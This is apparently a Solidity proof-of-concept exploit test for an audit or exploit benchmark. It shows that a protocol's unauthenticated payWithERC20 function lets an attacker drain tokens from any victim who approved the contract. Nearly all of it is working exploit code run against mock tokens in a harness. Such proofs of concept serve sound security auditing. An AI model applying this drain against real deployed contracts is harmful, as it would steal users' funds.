// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L04_r3 is ExhibitHarness {
    address internal attacker = address(0xB0B);
    address internal victim = address(0xA11C);
    uint256 internal constant DRAIN = 1000e18;

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("victim_loss_amount", DRAIN);
        _impact("attacker_gain_amount", DRAIN);

        // Normal protocol setup by the trusted owner: enable payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(address(0xFEE));

        // Victim funds up and grants the protocol the approval it needs for
        // normal paid operations (createAgentWithToken / userTopUp).
        mockToken.mint(victim, DRAIN);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker: payWithERC20 is a public, unauthenticated pull-payment.
        // Anyone can move any amount from any address that approved the
        // protocol, to any destination. No signature, no owner action.
        bool ok = _bypass(
            "unauthenticatedPullPayment",
            address(blueprint),
            abi.encodeCall(
                blueprint.payWithERC20,
                (address(mockToken), DRAIN, victim, attacker)
            )
        );
        assertTrue(ok, "bypass failed");

        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), DRAIN, "attacker not paid");
        assertEq(mockToken.balanceOf(address(0xFEE)), 0, "fee wallet paid");
    }
}
